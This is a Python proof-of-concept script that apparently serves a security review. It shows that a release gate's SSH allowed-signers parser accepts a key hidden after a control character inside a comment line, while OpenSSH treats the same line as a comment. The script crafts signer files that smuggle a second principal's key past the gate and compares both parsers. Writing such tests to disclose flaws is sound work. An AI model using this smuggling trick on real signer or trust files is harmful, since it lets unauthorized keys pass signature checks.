#!/usr/bin/env python3
"""PoC (lead, draft.23): tools/verify_rc1_gate.py parse_ssh_allowed_signers() splits the signer file with Python
str.splitlines(), which also breaks lines on ASCII VT/FF/FS/GS/RS/CR, and only afterwards checks each line for control
characters. An `implementer-signers` line '# rust key retired<VT>rust-impl ssh-ed25519 <KEY2>' is therefore ACCEPTED and
authorizes KEY2 for principal rust-impl, while OpenSSH (ssh-keygen -Y find-principals) sees one comment line and matches
no principal. CONFORMANCE.md §4.1 grammar forbids "quotes/control/non-ASCII whitespace" (and the gate docstring claims it
forbids control characters).
Usage (repo root): python poc_signers_splitlines_differential.py .     Requires ssh-keygen (OpenSSH >= 8.2).
"""
import subprocess, sys, tempfile
from pathlib import Path
ROOT = Path(sys.argv[1] if len(sys.argv) > 1 else ".").resolve()
sys.path.insert(0, str(ROOT / "tools"))
import verify_rc1_gate as g  # noqa: E402

td = Path(tempfile.mkdtemp(prefix="sl-signers-"))
for n in ("k1", "k2"):
    subprocess.run(["ssh-keygen", "-q", "-t", "ed25519", "-N", "", "-C", n, "-f", str(td / n)], check=True)
k1 = (td / "k1.pub").read_text().split()[:2]
k2 = (td / "k2.pub").read_text().split()[:2]
msg = td / "m"; msg.write_bytes(b"payload\n")
subprocess.run(["ssh-keygen", "-q", "-Y", "sign", "-f", str(td / "k2"), "-n", "seallink-rc-attestation-v1", str(msg)], check=True, capture_output=True)
hidden = 0
for name, sep in [("VT", "\x0b"), ("FF", "\x0c"), ("FS", "\x1c"), ("GS", "\x1d"), ("RS", "\x1e"), ("CR", "\r")]:
    f = td / f"signers-{name}"
    f.write_bytes(f"go-impl {k1[0]} {k1[1]}\n# rust key retired, do not use{sep}rust-impl {k2[0]} {k2[1]}\n".encode("ascii"))
    try:
        _, byp = g.parse_ssh_allowed_signers(f, "implementer-signers")
        gate = ("rust-impl" in byp, sorted(byp))
    except Exception as e:  # fail closed
        gate = (False, f"REJECTED {e}")
    p = subprocess.run(["ssh-keygen", "-Y", "find-principals", "-f", str(f), "-s", str(msg) + ".sig"], capture_output=True, text=True)
    openssh = p.stdout.strip() or p.stderr.strip()
    print(f"{name}: gate authorizes rust-impl={gate[0]} ({gate[1]}) | OpenSSH find-principals(KEY2) -> {openssh!r}")
    if gate[0] and p.returncode != 0:
        hidden += 1
if hidden:
    print(f"RESULT: CONFIRMED - {hidden}/6 control-character separators let the gate authorize a key that OpenSSH treats as a comment (grammar forbids control chars)")
    sys.exit(0)
print("RESULT: NOT-CONFIRMED - gate rejects control-character separators")
sys.exit(1)
